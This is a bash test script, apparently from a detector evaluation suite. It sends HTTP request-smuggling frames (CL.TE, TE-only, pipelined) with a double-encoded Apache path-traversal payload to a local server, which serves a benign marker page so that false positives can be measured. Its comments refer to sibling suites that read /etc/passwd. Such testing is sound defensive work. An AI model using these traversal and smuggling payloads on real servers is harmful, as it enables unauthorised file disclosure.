#!/bin/bash
# FALSE-POSITIVE suite: apply the same technique as the leak suites — HTTP
# request smuggling framing (CL.TE / TE) combined with pipelining — but serve a
# benign TEST PAGE instead of /etc/passwd. The test page (fptest.html, placed in
# the Apache webroot) carries the marker "FPTEST" and no "root:x:" line. A
# technique-based detector that flags the smuggling frame would raise a FALSE
# POSITIVE on benign content: expected no leak, actual leak of the benign page.
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/usr/local/apache2/htdocs/fptest.html"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# benign test page is served (expected leak=no).
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | net_send "$log" > "$log" 2>&1
    check "$name" "$log" no
}

# Override check(): "leak" = the benign test page was served (marker FPTEST
# present AND no root:x:). All cases assert expected leak=no, so the confusion
# matrix classifies them as false_positive. Also appends one analysis row to
# the category results.csv.
check() {
    local name="$1"; local log="$2"
    local leak=no
    if grep -q "FPTEST" "$log" && ! grep -q "root:x:" "$log"; then
        leak=yes
    fi
    local res=FAIL reason
    if [ "$leak" = "yes" ]; then
        res=PASS
        echo "PASS: $name (leak=yes expected leak=no)"
        PASS=$((PASS+1))
        reason="false positive: benign test page served (marker FPTEST present, no /etc/passwd)"
    else
        echo "FAIL: $name (expected leak=no, got $leak)"
        FAIL=$((FAIL+1))
        reason="no false positive: benign test page not served (FPTEST marker absent)"
    fi
    csv_row "$name" "$log" no "$leak" "$res" "$reason"
}

evasion "1. CL+TE smuggling frame (TE honored) to the test page"
fp_clte() {
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp1_cl_te_testpage fp_clte

evasion "2. Pipelined clean GET then CL.TE smuggling to the test page"
fp_clean_smuggled() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp2_clean_then_smuggled fp_clean_smuggled

evasion "3. TE-only keep-alive smuggling, test page in the middle"
fp_te_middle() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"
    printf 'GET /icons/ HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$PORT"
}
fp_case fp3_te_only_middle fp_te_middle

finish